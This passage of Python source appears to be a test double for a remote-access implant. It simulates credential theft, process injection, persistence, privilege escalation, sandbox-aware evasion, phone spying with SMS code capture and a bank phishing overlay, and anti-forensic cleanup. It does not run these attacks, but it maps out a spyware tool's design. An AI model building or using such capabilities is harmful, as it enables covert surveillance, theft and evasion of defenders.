                kind = str(task.get("kind", ""))
                if kind in ("session.open", "session.input", "session.close"):
                    # The interactive session: the id travels with the first
                    # chunk, the input is echoed back as a chunk of the
                    # session, and closing the session ends the open task.
                    self._session_task(kind, task, sess, stream)
                    continue
                if str(task.get("id", "")) in cancelled:
                    # The command is still reported so the server can show that
                    # it was cancelled and that nothing ran.
                    self.cancelled_ids.append(str(task.get("id", "")))
                    outcome = (125, b"", "cancelled before execution", {})
                else:
                    outcome = self._execute(task)
                body: Dict[str, Any] = {
                    "id": task.get("id", ""),
                    "code": outcome[0],
                    "out": outcome[1],
                    "err": outcome[2],
                }
                if len(outcome) > 3 and outcome[3]:
                    body.update(outcome[3])
                stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))
                self.completed.set()
            stream.send_frame(sess.encrypt(wire.MsgType.BYE, {}))
            self.sent_bye = True
        finally:
            stream.close()

    def _session_task(self, kind: str, task: Dict[str, Any], sess: Any,
                      stream: Any) -> None:
        """Run one of the interactive session tasks."""
        task_id = str(task.get("id", ""))
        args = task.get("args") or {}
        if kind == "session.open":
            sid = new_id("s")
            self.sessions[sid] = {"task_id": task_id, "buffer": b""}
            body = {
                "id": task_id, "code": 0, "out": b"", "err": "",
                "partial": True, "session": sid,
            }
            stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))
            return
        sid = str(args.get("session", ""))
        session = self.sessions.get(sid)
        if session is None:
            body = {"id": task_id, "code": 1, "out": b"",
                    "err": f"unknown session {sid}"}
            stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))
            return
        if kind == "session.input":
            data = args.get("data", b"")
            if isinstance(data, str):
                data = data.encode()
            session["buffer"] += bytes(data)
            # The echo belongs to the session, not to the input task: the
            # operator reads one stream.
            body = {
                "id": session["task_id"], "code": 0, "out": bytes(data),
                "err": "", "partial": True, "session": sid,
            }
            stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))
            body = {"id": task_id, "code": 0, "out": b"", "err": "", "session": sid}
            stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))
            return
        # session.close
        buffer = session["buffer"]
        self.sessions.pop(sid, None)
        body = {"id": session["task_id"], "code": 0, "out": buffer, "err": "",
                "session": sid}
        stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))
        body = {"id": task_id, "code": 0, "out": b"", "err": "", "session": sid}
        stream.send_frame(sess.encrypt(wire.MsgType.RESULT, body))

    # ---- persistence ---------------------------------------------------
    #
    # The catalogue the mock pretends to have.  It is a small one: the
    # point of the mock is that the server, the console and the tests see
    # the same shape, not that the fake host is a real Windows machine.
    PERSIST_CATALOGUE = {
        "registry.run": ("HKCU Run key", "logon"),
        "schtasks": ("Scheduled task", "schedule"),
        "systemd.user": ("systemd user unit", "boot"),
        "cron.user": ("User crontab", "schedule"),
        "launchd.agent": ("LaunchAgent", "logon"),
        "startup": ("Startup folder", "logon"),
    }

    # The material the fake host pretends to have found.  The shape is the
    # shape of the real thing: a kind, a source, an account, a target and
    # a confidence, and the value only when the operator asked for it.
    CRED_CATALOGUE = [
        {"kind": "password", "source": "vault", "account": "CORP\\alice",
         "target": "\\\\fileserver\\finance", "confidence": 85,
         "secret": "correct-horse-battery-staple"},
        {"kind": "hash", "source": "lsass", "account": "CORP\\bob",
         "target": "ntlm", "confidence": 45, "secret": "aad3b435b51404eeaad3b435b51404ee"},
        {"kind": "ticket", "source": "kerberos", "account": "CORP\\alice",
         "target": "krbtgt/CORP.LOCAL", "confidence": 50,
         "secret": "ticket-material"},
        {"kind": "key", "source": "ssh", "account": "ubuntu",
         "target": "/home/ubuntu/.ssh/id_ed25519", "confidence": 95,
         "secret": "-----BEGIN OPENSSH PRIVATE KEY-----"},
        {"kind": "token", "source": "file", "account": "ubuntu",
         "target": "/home/ubuntu/.aws/credentials", "confidence": 70,
         "secret": "AKIAIOSFODNN7EXAMPLE"},
    ]

    def _creds(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The credential collection of the fake host."""
        mode = str(args.get("mode", "vault") or "vault")
        raw = bool(args.get("raw", False))
        wanted = [e for e in self.CRED_CATALOGUE
                  if mode in ("all", "") or e["source"] == mode
                  or (mode == "local" and e["source"] in ("file", "ssh", "kerberos"))]
        entries = []
        for entry in wanted:
            record = dict(entry)
            if not raw:
                record["secret"] = ""
            record["redacted"] = not raw
            record["length"] = len(str(entry.get("secret", "")))
            record["note"] = f"found by the {entry['source']} collector"
            entries.append(record)
        lines = [f"{'KIND':<10} {'SOURCE':<10} {'ACCOUNT':<20} {'TARGET':<28} LENGTH"]
        for entry in entries:
            lines.append(
                f"{entry['kind']:<10} {entry['source']:<10} {entry['account']:<20} "
                f"{entry['target']:<28} {entry['length']}"
            )
        if not raw:
            lines.append("the material itself was left out: ask for it with raw=true")
        counts: Dict[str, int] = {}
        for entry in entries:
            counts[entry["kind"]] = counts.get(entry["kind"], 0) + 1
        meta = {
            "creds": entries,
            "creds_total": len(entries),
            "creds_counts": counts,
        }
        return 0, ("\n".join(lines) + "\n").encode(), "", meta

    def _tokens(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The token list of the fake host."""
        wanted = args.get("session")
        tokens = [
            {"pid": 4, "process": "System", "account": "NT AUTHORITY\\SYSTEM", "session": 0},
            {"pid": 612, "process": "winlogon.exe", "account": "NT AUTHORITY\\SYSTEM", "session": 1},
            {"pid": 1180, "process": "explorer.exe", "account": "CORP\\alice", "session": 1},
            {"pid": 2244, "process": "svchost.exe", "account": "NT AUTHORITY\\LOCAL SERVICE", "session": 0},
        ]
        if wanted is not None:
            session = int(wanted)
            tokens = [t for t in tokens if t["session"] == session]
        lines = [f"{'PID':<8} {'PROCESS':<20} {'ACCOUNT':<32} SESSION"]
        for token in tokens:
            lines.append(f"{token['pid']:<8} {token['process']:<20} "
                         f"{token['account']:<32} {token['session']}")
        return 0, ("\n".join(lines) + "\n").encode(), "", {
            "tokens": tokens,
            "tokens_total": len(tokens),
        }

    def _module(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """Run a module in memory.

        The manifest is the contract: it says what the module is, what it
        needs from the host and what it takes.  The implant refuses a module
        whose manifest it cannot read, a module that needs a capability it
        does not have, and arguments that do not fit the schema.  The refusal
        happens here, on the target, and the reason travels back with the
        result.
        """
        data = args.get("data") or b""
        name = str(args.get("name", "module"))
        raw = args.get("manifest")
        if not isinstance(raw, dict):
            return 1, b"", "the module has no manifest", {}
        magic = str(raw.get("magic", ""))
        if magic != MODULE_MAGIC:
            return 1, b"", f"the manifest of the module is not one of ours: {magic}", {}
        abi = int(raw.get("abi", 0) or 0)
        if abi != MODULE_ABI:
            return 1, b"", (f"the module speaks the version {abi} of the module ABI, "
                            f"this implant speaks {MODULE_ABI}"), {}
        caps = list(raw.get("caps") or [])
        missing = [cap for cap in caps if cap not in AGENT_CAPS]
        if missing:
            return 1, b"", ("the module needs what this implant cannot do: "
                            + ", ".join(missing)), {}
        module_args = args.get("args") or {}
        if not isinstance(module_args, dict):
            module_args = {}
        try:
            values = _module_arguments(raw, module_args)
        except ValueError as exc:
            return 1, b"", str(exc), {}
        fmt = str(raw.get("format", "coff") or "coff").lower()
        if fmt in ("wasm", "webassembly"):
            return _run_wasm(bytes(data), values, caps, name)
        if fmt == "script":
            return _run_script(bytes(data), values, caps, name)
        if fmt not in ("coff", "bof", "pe", "object", "shellcode"):
            return 1, b"", f"the format {fmt} of the module is not one I know", {}
        return 0, f"module {name} ran in memory ({len(bytes(data))} bytes)\n".encode(), "", {
            "module": name,
            "format": fmt,
            "args": values,
        }

    def _inject(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """Move a payload into a process.

        The test double cannot move anything into a real process, but it
        answers exactly like the implant does: the same report, the same
        metadata and the same refusals.  The rules are the ones of the
        implant: a migration needs a target and an image, and a migration
        that moves the implant out of its own process asks the beacon to
        stop.
        """
        mode = str(args.get("mode", "reflect") or "reflect")
        payload = args.get("data") or b""
        if isinstance(payload, str):
            payload = payload.encode()
        payload = bytes(payload)
        if mode != "migrate":
            pid = int(args.get("pid", 0) or 0)
            if not pid:
                return 1, b"", "inject requires args.pid", {}
            return 0, (f"reflected {len(payload)} bytes into pid {pid}\n"
                       ).encode(), "", {"inject_pid": pid}
        pid = int(args.get("pid", 0) or 0)
        spawn = str(args.get("spawn", "") or "")
        if not pid and not spawn:
            return 1, b"", ("migrate: the migration needs a target "
                            "(args.pid or args.spawn)"), {}
        if not payload:
            return 1, b"", "migrate: the migration needs an image to move", {}
        outbound = bool(args.get("out", False))
        resumed = bool(args.get("resume", False))
        # The test double hands out a pid of its own, so the report of the
        # migration is the one the operator expects.
        target = pid or 4242
        lines = [f"moved {len(payload)} bytes into pid {target} "
                 f"({'spawned by the implant' if spawn else 'already running'})"]
        if not spawn:
            lines.append("suspended and resumed 1 threads of the target")
        elif not resumed:
            lines.append("the process stays hollow: the payload is the only "
                         "thing in it")
        lines.append("the new process inherits the identity of the agent")
        meta: Dict[str, Any] = {
            "migrated": True,
            "migrate_pid": target,
            "migrate_spawned": bool(spawn),
            "migrate_threads": 0 if spawn else 1,
            "migrate_agent": self.agent_id,
        }
        if outbound:
            # The implant leaves its own process: the answer is sent first,
            # and the beacon stops right after it.
            meta["exit_after"] = True
            self._stop.set()
        return 0, ("\n".join(lines) + "\n").encode(), "", meta

    def _escalate(self, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The privilege escalation of the fake host."""
        mode = str(args.get("mode", "privileges") or "privileges")
        if mode in ("token", "system"):
            attempts = [{
                "technique": "token.system",
                "outcome": "worked",
                "detail": "the implant runs as NT AUTHORITY\\SYSTEM",
                "side_effects": ["the implant is SYSTEM on this host"],
            }]
            report = "token.system          worked (NT AUTHORITY\\SYSTEM)\n"
        else:
            attempts = [
                {"technique": "privilege.SeDebugPrivilege",
                 "outcome": "worked",
                 "detail": "SeDebugPrivilege (read the memory of other processes)",
                 "side_effects": ["the implant token carries SeDebugPrivilege"]},
                {"technique": "privilege.SeImpersonatePrivilege",
                 "outcome": "worked",
                 "detail": "SeImpersonatePrivilege (impersonate the tokens of other accounts)",
                 "side_effects": ["the implant token carries SeImpersonatePrivilege"]},
                {"technique": "privilege.SeTakeOwnershipPrivilege",
                 "outcome": "unavailable",
                 "detail": "the host does not know this privilege",
                 "side_effects": []},
            ]
            report = "SeDebugPrivilege            enabled\n"
            report += "SeImpersonatePrivilege      enabled\n"
            report += "SeTakeOwnershipPrivilege    unavailable\n"
        return 0, report.encode(), "", {
            "escalations": attempts,
            "escalations_total": len(attempts),
        }

    def _remote(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The remote execution through the pivot."""
        protocol = str(args.get("protocol", "") or kind.split(".")[0])
        target = str(args.get("target", "") or "")
        command = str(args.get("command", "") or args.get("query", "") or "")
        if not target:
            return 1, b"", "remote: the target is required", {}
        lines = [
            f"protocol : {protocol} (target {target})",
            f"step     : the pivot ran the command on {target}",
            f"output   :",
            f"{protocol} on {target}: {command}",
        ]
        return 0, ("\n".join(lines) + "\n").encode(), "", {
            "remote_protocol": protocol,
            "remote_target": target,
        }

    def _persist_auto(self) -> str:
        """The technique the mock picks when the operator said "auto"."""
        platform = sys.platform
        if platform.startswith("win"):
            return "registry.run"
        if platform == "darwin":
            return "launchd.agent"
        return "systemd.user"

    def _persist_meta(self) -> Dict[str, Any]:
        """The metadata of a persistence result.

        The entries travel with the result, exactly like the beacon sends
        them, so the server keeps the record of what is installed.
        """
        broken = len([e for e in self.persist if e.get("state") == "broken"])
        return {
            "persist": [dict(entry) for entry in self.persist],
            "persist_total": len(self.persist),
            "persist_broken": broken,
        }

    def _persist_report(self, title: str) -> Tuple[int, bytes, str, Dict[str, Any]]:
        lines = [title]
        for entry in self.persist:
            lines.append(
                f"{entry.get('technique', '?'):<24} {entry.get('state', '?'):<10} "
                f"{entry.get('location', '')}"
            )
        if not self.persist:
            lines.append("nothing is installed on this host")
        return 0, ("\n".join(lines) + "\n").encode(), "", self._persist_meta()

    def _persistence(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The persistence lifecycle of the fake host."""
        if kind == "persist":
            method = str(args.get("method", "auto") or "auto")
            if method == "auto":
                method = self._persist_auto()
            label, trigger = self.PERSIST_CATALOGUE.get(method, ("Entry", "logon"))
            name = str(args.get("name", "") or "update-service")
            # One entry per technique: installing twice does not pile up.
            self.persist = [e for e in self.persist if e.get("technique") != method]
            self.persist.append({
                "technique": method,
                "name": name,
                "trigger": trigger,
                "location": f"/mock/{method}",
                "detail": f"{label} installed",
                "state": "installed",
                "installed_at": str(_now()),
            })
            return self._persist_report(f"{label}: installed")
        if kind == "unpersist":
            method = str(args.get("method", "all") or "all")
            if method == "all":
                self.persist = []
            else:
                self.persist = [e for e in self.persist if e.get("technique") != method]
            return self._persist_report("the entries were removed")
        if kind == "persist.list":
            return self._persist_report("the persistence of this host")
        if kind == "persist.verify":
            # The mock cannot really read a registry key back, so it checks
            # the one thing it knows: the entries are still in its state.
            #
            # The one extra argument is "break": it names an entry that was
            # removed behind the operator's back, so the alert path can be
            # exercised without a real host.
            broken = str(args.get("break", "") or "")
            for entry in self.persist:
                entry["state"] = "broken" if entry.get("technique") == broken else "installed"
            return self._persist_report("the entries were checked")
        if kind == "persist.migrate":
            source = str(args.get("from", "") or "")
            target = str(args.get("to", "") or "")
            if not source or not target:
                return 1, b"", "persist.migrate needs args.from and args.to", {}
            if not [e for e in self.persist if e.get("technique") == source]:
                return 1, b"", f"persist.migrate: {source} is not installed", {}
            code, out, err, meta = self._persistence("persist", {"method": target})
            if code != 0:
                return code, out, err, meta
            code, out, err, meta = self._persistence("unpersist", {"method": source})
            return code, out, err, meta
        if kind == "persist.health":
            broken = len([e for e in self.persist if e.get("state") == "broken"])
            if not self.persist:
                verdict = "broken"
            elif broken == 0:
                verdict = "covered"
            elif broken == len(self.persist):
                verdict = "broken"
            else:
                verdict = "degraded"
            code, out, err, meta = self._persist_report("the persistence of this host")
            return code, b"persistence: " + verdict.encode() + b"\n" + out, err, meta
        return 2, b"", f"unsupported persistence task {kind}", {}

    # ---- the posture engine (mirrors implant/rust/src/evade.rs) ---------
    #
    # The postures the fake host can be in.  The point of the mock is the
    # shape, not the truth: the server, the console and the tests have to
    # see the same fields the real beacon sends.
    POSTURE_CATALOGUE = {
        "workstation": {
            "label": "workstation", "virtual": False, "workstation": True,
            "developer": False, "lab": False, "sandbox": False,
            "confidence": 70, "severity": 0,
        },
        "server": {
            "label": "server", "virtual": False, "workstation": False,
            "developer": False, "lab": False, "sandbox": False,
            "confidence": 60, "severity": 0,
        },
        "developer": {
            "label": "developer box", "virtual": False, "workstation": True,
            "developer": True, "lab": False, "sandbox": False,
            "confidence": 80, "severity": 0,
        },
        "lab": {
            "label": "lab machine virtual", "virtual": True, "workstation": True,
            "developer": False, "lab": True, "sandbox": False,
            "confidence": 75, "severity": 15,
        },
        "sandbox": {
            "label": "analyst sandbox virtual", "virtual": True,
            "workstation": True, "developer": False, "lab": True,
            "sandbox": True, "confidence": 95, "severity": 95,
        },
    }

    def _posture(self, args: Dict[str, Any]) -> Dict[str, Any]:
        """The posture of the fake host.

        The operator may name the posture, so the tests can exercise the
        behaviour of a sandbox without a real analysis machine.
        """
        name = str(args.get("posture", "") or self.posture_name)
        posture = dict(self.POSTURE_CATALOGUE.get(name, self.POSTURE_CATALOGUE["workstation"]))
        posture["artefacts"] = []
        if posture.get("sandbox"):
            posture["artefacts"] = [
                {"name": "sbiedll", "class": "sandbox", "severity": 95,
                 "confidence": 95, "detail": "the module SbieDll.dll is loaded"},
            ]
        elif posture.get("virtual"):
            posture["artefacts"] = [
                {"name": "vmwaretools", "class": "virtualisation", "severity": 15,
                 "confidence": 80, "detail": "the process VMwareTools.exe is running"},
            ]
        return posture

    def _posture_factor(self, posture: Dict[str, Any]) -> int:
        """The factor the sleep interval is multiplied with."""
        settings = self.evade.get("settings") or {}
        factor = 100
        if posture.get("virtual"):
            factor = factor * int(settings.get("virtual_factor", 125)) // 100
        if posture.get("lab"):
            factor = factor * int(settings.get("lab_factor", 100)) // 100
        if posture.get("developer"):
            factor = factor * int(settings.get("developer_factor", 100)) // 100
        if posture.get("sandbox") and settings.get("slow_on_sandbox", True):
            factor = factor * int(settings.get("sandbox_factor", 200)) // 100
        return factor

    def _posture_meta(self, posture: Dict[str, Any]) -> Dict[str, Any]:
        """The metadata of a posture result."""
        settings = self.evade.get("settings") or {}
        silent = bool(posture.get("sandbox")) and bool(settings.get("silence_on_sandbox", False))
        return {
            "posture": dict(posture),
            "posture_sleep_factor": self._posture_factor(posture),
            "posture_silent": silent,
        }

    def _posture_report(self, posture: Dict[str, Any]) -> str:
        """The posture as a report for the operator."""
        lines = [
            f"posture: {posture.get('label', '?')}",
            f"posture: confidence {posture.get('confidence', 0)}%, "
            f"severity {posture.get('severity', 0)}%",
            "posture: virtual={} workstation={} developer={} lab={} sandbox={}".format(
                posture.get("virtual"), posture.get("workstation"),
                posture.get("developer"), posture.get("lab"),
                posture.get("sandbox"),
            ),
        ]
        for artefact in posture.get("artefacts") or []:
            lines.append(
                "posture: artefact {} [{}] severity {} confidence {}: {}".format(
                    artefact.get("name"), artefact.get("class"),
                    artefact.get("severity"), artefact.get("confidence"),
                    artefact.get("detail"),
                )
            )
        return "\n".join(lines) + "\n"

    def _window(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The window of the fake phone, seen through the accessibility service.

        The mock is not a phone, so it answers with the shape of the answer:
        the same lines the phone sends, so the console and the tests see
        one shape everywhere.
        """
        needle = str(args.get("needle", "") or "")
        value = str(args.get("value", "") or "")
        direction = str(args.get("direction", "forward") or "forward")
        action = str(args.get("action", "back") or "back")
        lines = [
            "ui: the accessibility service is enabled",
            "ui: package: com.android.settings",
            "ui:   [android:id/title] Settings",
            "ui:   [android:id/summary] Network & internet",
            "ui: nodes: 42",
        ]
        if kind == "ui.screen":
            lines.append("ui: the window shows the text of the application")
        elif kind == "ui.events":
            lines = [
                "ui: the accessibility service is enabled",
                "ui:   com.android.settings | android.app.Activity | Settings",
            ]
        elif kind == "ui.tap":
            lines.append(
                "ui: pressed: [android:id/title] Settings (the window accepted it)"
            )
            if needle:
                lines.append("ui: the needle was \"{}\"".format(needle))
        elif kind == "ui.text":
            lines.append(
                "ui: wrote into: [android:id/edit] Search (the window accepted it)"
            )
            if value:
                lines.append("ui: the text was \"{}\"".format(value))
        elif kind == "ui.scroll":
            lines.append("ui: scrolled {} (the window accepted it)".format(direction))
        elif kind == "ui.global":
            lines.append("ui: global {} (the phone accepted it)".format(action))
        meta = {"ui": {"action": kind, "needle": needle, "value": value,
                       "direction": direction, "global": action}}
        return 0, ("\n".join(lines) + "\n").encode(), "", meta

    def _senses(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The senses of the fake phone.

        The mock is not a phone, so it answers with the shape of the
        answer: the same lines the phone sends, so the console and the
        tests see one shape everywhere.  The phone reports the
        permissions it does not have, and the mock does the same, so a
        test that reads the mock knows what a real phone would answer.
        """
        action = str(args.get("action", "status") or "status")
        limit = int(args.get("limit", 200) or 200)
        lines: List[str] = []
        meta: Dict[str, Any] = {}
        if kind == "gps.locate":
            lines = [
                "gps.locate: 2 rows",
                "  source=fix | provider=gps | lat=41.008200 | lon=28.978400"
                " | alt=52.0 | speed=0.10 | bearing=0.0 | accuracy=8.0"
                " | time=1730000000000",
                "  source=last_known | provider=network | lat=41.008100"
                " | lon=28.978300 | alt=51.0 | speed=0.00 | bearing=0.0"
                " | accuracy=1200.0 | time=1729999000000",
            ]
            meta = {"rows": 2}
        elif kind == "wifi.dump":
            lines = [
                "wifi.dump: 3 rows",
                "  source=connection | ssid=home-wifi | bssid=aa:bb:cc:dd:ee:ff"
                " | rssi=-52 | frequency=2437 | link_speed=300",
                "  source=scan | ssid=home-wifi | bssid=aa:bb:cc:dd:ee:ff"
                " | rssi=-52 | frequency=2437 | capabilities=WPA2",
                "  source=scan | ssid=neighbour | bssid=11:22:33:44:55:66"
                " | rssi=-71 | frequency=5180 | capabilities=WPA2",
                "wifi.dump: the saved networks are not readable: since Android 10"
                " only the owner of the profile sees them",
            ]
            meta = {"rows": 3}
        elif kind == "bluetooth.scan":
            lines = [
                "bluetooth.scan: 2 rows",
                "  source=paired | name=Headset | address=AA:BB:CC:DD:EE:F0"
                " | type=3 | bonded=yes",
                "  source=discovery | name=Speaker | address=AA:BB:CC:DD:EE:F1"
                " | type=1 | bonded=no",
            ]
            meta = {"rows": 2}
        elif kind == "contacts.dump":
            lines = [
                "contacts.dump: 2 rows",
                "  id=1 | name=Deniz Aydin | number=+905550000001",
                "  id=2 | name=Deniz Aydin | email=deniz@example.org",
                "contacts.dump: read 2 contact records",
            ]
            meta = {"rows": 2}
        elif kind == "sms.dump":
            lines = [
                "sms.dump: 2 rows",
                "  id=41 | address=+905550000002 | type=inbox | date=1730000000000"
                " | read=0 | body=your code is 482913",
                "  id=40 | address=+905550000002 | type=sent | date=1729999000000"
                " | read=1 | body=thank you",
                "sms.dump: read 2 messages, 2 of them with a body",
            ]
            meta = {"rows": 2}
        elif kind == "call.logs":
            lines = [
                "call.logs: 1 rows",
                "  id=7 | number=+905550000003 | name=unknown | duration=42"
                " | date=1730000000000 | type=missed",
                "call.logs: read 1 calls",
            ]
            meta = {"rows": 1}
        elif kind == "emulator.detect":
            lines = [
                "emulator.detect: this phone looks like a real phone (confidence 8%)",
                "emulator.detect: fingerprint = google/husky/husky:14/up1a.231105.003/11216751:user/release-keys",
                "emulator.detect: model = Pixel 7",
                "emulator.detect: hardware = husky",
                "emulator.detect: brand = google",
                "emulator.detect: accelerometer = present",
                "emulator.detect: no signal fired",
            ]
            meta = {"emulated": False, "confidence": 8}
        elif kind in ("sms.watch", "clipboard.sniff", "notifications.watch"):
            if action == "start":
                lines = ["{}: the watcher is running".format(kind)]
            elif action == "stop":
                lines = ["{}: the watcher was stopped".format(kind)]
            elif action == "poll":
                lines = [
                    "{}: the queue of the watcher is empty".format(kind),
                ]
                meta = {"watch_total": 0}
            else:
                lines = [
                    "{}: the watcher is running".format(kind),
                    "{}: the queue holds 0 items".format(kind),
                ]
            meta["watch"] = kind
        elif kind in ("media.mic", "media.camera"):
            lines = [
                "{}: the capture is at /data/user/0/io.umbra.beacon/files/{}".format(
                    kind, "mic-1730000000000.m4a" if kind == "media.mic" else "camera-1730000000000.jpg"),
                "{}: 4096 bytes, sha256 {}".format(
                    kind, "0" * 64),
            ]
            meta = {"capture": kind}
        elif kind in ("live.screen", "ui.stream"):
            if action == "request":
                lines = ["{}: the phone asks the user for the capture of the screen".format(kind)]
            elif action == "capture":
                lines = [
                    "{}: the picture is at /data/user/0/io.umbra.beacon/files/screen-1730000000000.jpg"
                    " (4096 bytes, sha256 {})".format(kind, "0" * 64),
                ]
            elif action == "frames":
                lines = ["{}: 0 pictures".format(kind)]
                meta = {"frames": 0}
            else:
                lines = ["{}: the capture of the screen was never asked for".format(kind)]
            meta["projection"] = kind
        elif kind == "phish.overlay":
            if action == "arm":
                lines = [
                    "phish.overlay: the overlay waits for 'com.example.bank'"
                    " with the fields username, password",
                ]
            elif action == "dismiss":
                lines = ["phish.overlay: the overlay was dismissed"]
            else:
                lines = ["phish.overlay: no overlay is armed"]
            meta = {"overlay": action}
        elif kind == "app.dump":
            lines = [
                "app.dump: 1 rows",
                "  package=com.example.chat | path=/data/data/com.example.chat/databases/msgstore.db"
                " | size=1048576 | copied=yes",
                "app.dump: the phone is rooted",
            ]
            meta = {"rows": 1}
        elif kind == "anti.forensic":
            lines = [
                "anti.forensic: removed 2 files, 8192 bytes",
                "anti.forensic: removed watch.queue",
                "anti.forensic: removed mic-1730000000000.m4a",
            ]
        elif kind == "evade.suicide":
            lines = [
                "evade.suicide: the implant is leaving the phone",
                "evade.suicide: the watcher of the messages was stopped",
                "evade.suicide: the persistence entries were taken away",
                "evade.suicide: the beacon was stopped",
            ]
        return 0, ("\n".join(lines) + "\n").encode(), "", meta

    def _desktop_senses(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The senses of the fake desktop.

        The mock is not a workstation, so it answers with the shape of the
        answer: the same lines the desktop beacon sends, so the console
        and the tests see one shape everywhere.  A family that the real
        implant cannot read says so here too, because a test that reads
        the mock has to know what a real desktop would answer.
        """
        action = str(args.get("action", "status") or "status")
        lines: List[str] = []
        meta: Dict[str, Any] = {}
        if kind == "window.list":
            lines = [
                "window.list: 3 windows",
                "  1024|shown|chrome|1920x1080|Invoice 2024 - Google Chrome",
                "  2048|shown|explorer|1280x720|Desktop",
                "  3312|hidden|ApplicationFrameHost|0x0|Background task",
            ]
            meta = {"windows": 3}
        elif kind == "clipboard.watch":
            if action == "start":
                lines = ["clipboard.watch: the watcher of the clipboard is running"]
            elif action == "stop":
                lines = ["clipboard.watch: the watcher of the clipboard was stopped"]
            elif action == "poll":
                lines = [
                    "clipboard.watch: 1 items",
                    "  clipboard 1730000000000 the password of the account is hunter2",
                ]
                meta = {"watch_total": 1}
            else:
                lines = [
                    "clipboard.watch: the watcher is running",
                    "clipboard.watch: the queue holds 1 items",
                ]
        elif kind == "screen.stream":
            lines = ["screen.stream: 5 frames"]
            meta = {"frames": 5}
        elif kind == "wifi.profiles":
            lines = [
                "wifi.profiles: 2 saved profiles",
                "  profile: Office-WiFi",
                "    SSID : Office-WiFi",
                "    Authentication : WPA2-Personal",
                "    Key Content : 5e9a-secret-key",
                "  profile: Guest",
                "    SSID : Guest",
                "    Authentication : Open",
                "wifi.profiles: the radio is on the channel 6",
            ]
            meta = {"rows": 4}
        elif kind in ("browser.creds", "browser.cookies"):
            label = "browser.cookies" if kind == "browser.cookies" else "browser.creds"
            want_passwords = kind == "browser.creds"
            want_cookies = kind == "browser.cookies" or bool(args.get("cookies"))
            lines = []
            records = []
            if want_passwords:
                lines += [
                    "  password | https://mail.example.org | user@example.org"
                    " | confidence 70 | the password of the browser, in the order of the file",
                    "  password | https://intranet.example.org | admin"
                    " | confidence 60 | the password of the browser is an encrypted blob of NSS",
                ]
                records += [
                    {
                        "kind": "password",
                        "source": "chrome",
                        "account": "user@example.org",
                        "target": "https://mail.example.org",
                        "confidence": 70,
                        "secret": "",
                        "length": 0,
                        "redacted": True,
                        "note": "the password of the browser, in the order of the file",
                    },
                    {
                        "kind": "password",
                        "source": "firefox",
                        "account": "admin",
                        "target": "https://intranet.example.org",
                        "confidence": 60,
                        "secret": "",
                        "length": 0,
                        "redacted": True,
                        "note": "the password of the browser is an encrypted blob of NSS",
                    },
                ]
            if want_cookies:
                lines += [
                    "  cookie | .example.org | sessionid"
                    " | confidence 95 | the cookie of the browser, decrypted",
                    "  cookie | intranet.example.org | csrf"
                    " | confidence 90 | the cookie of the browser, in the clear",
                ]
                records += [
                    {
                        "kind": "cookie",
                        "source": "chrome",
                        "account": "sessionid",
                        "target": ".example.org",
                        "confidence": 95,
                        "secret": "",
                        "length": 0,
                        "redacted": True,
                        "note": "the cookie of the browser, decrypted",
                    },
                    {
                        "kind": "cookie",
                        "source": "firefox",
                        "account": "csrf",
                        "target": "intranet.example.org",
                        "confidence": 90,
                        "secret": "",
                        "length": 0,
                        "redacted": True,
                        "note": "the cookie of the browser, in the clear",
                    },
                ]
            lines = [
                f"{label}: {len(records)} pieces of material in 2 profiles",
            ] + lines + [
                f"{label}: chrome: /home/operator/.config/google-chrome/Default/Login Data",
                f"{label}: firefox: /home/operator/.mozilla/firefox/P6R2.default/logins.json",
            ]
            meta = {"creds": records, "creds_total": len(records)}
        elif kind == "av.survey":
            lines = [
                "av.survey: the products of the security centre",
                "  Windows Defender Antivirus|397568",
                "av.survey: the services of the security software",
                "  WinDefend",
            ]
            meta = {"rows": 2}
        elif kind == "usb.history":
            lines = [
                "usb.history: 2 values in the history",
                "  HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_SanDisk",
                "  usb.history: the devices that are attached now",
                "  SanDisk Ultra USB 3.0",
            ]
            meta = {"rows": 2}
        elif kind == "proc.memory":
            pid = str(args.get("pid", "0") or "0")
            lines = [
                "proc.memory: the dump of the process {} is at "
                "/home/operator/.umbra/memory-{}-1730000000000.dmp (1048576 bytes)".format(pid, pid),
            ]
            meta = {"secrets": 2}
        return 0, ("\n".join(lines) + "\n").encode(), "", meta

    def _evasion(self, kind: str, args: Dict[str, Any]) -> Tuple[int, bytes, str, Dict[str, Any]]:
        """The posture engine of the fake host."""
        if kind == "host.guide":
            # The guide of the host: what keeps the implant alive here.
            #
            # The mock is not a real host, so it answers with the shape of
            # the answer: the same keys the desktop beacon sends, so the
            # console and the tests see one shape everywhere.
            idle = int(self.evade.get("idle_seconds", 0) or 0)
            power = str(self.evade.get("power", "mains"))
            entries = self.persist
            lines = [
                "guide: the machine has been idle for {} seconds".format(idle),
                "guide: the machine runs on the {}".format(power),
                "guide: {} persistence entries are installed".format(len(entries)),
                "guide: a desktop has no vendor rules; what stops the implant here "
                "is the deletion of its file and the replacement of its binary",
            ]
            meta = {"guide": {"idle_seconds": idle, "power": power,
                              "persistence": len(entries)}}
            return 0, ("\n".join(lines) + "\n").encode(), "", meta
        if kind == "evade.report":
            posture = self._posture(args)
            text = self._posture_report(posture)
            return 0, text.encode(), "", self._posture_meta(posture)
        if kind == "evade.posture":
            settings = self.evade.setdefault("settings", {})
            for name in ("silence_on_sandbox", "slow_on_sandbox"):
                if name in args:
                    settings[name] = bool(args[name])
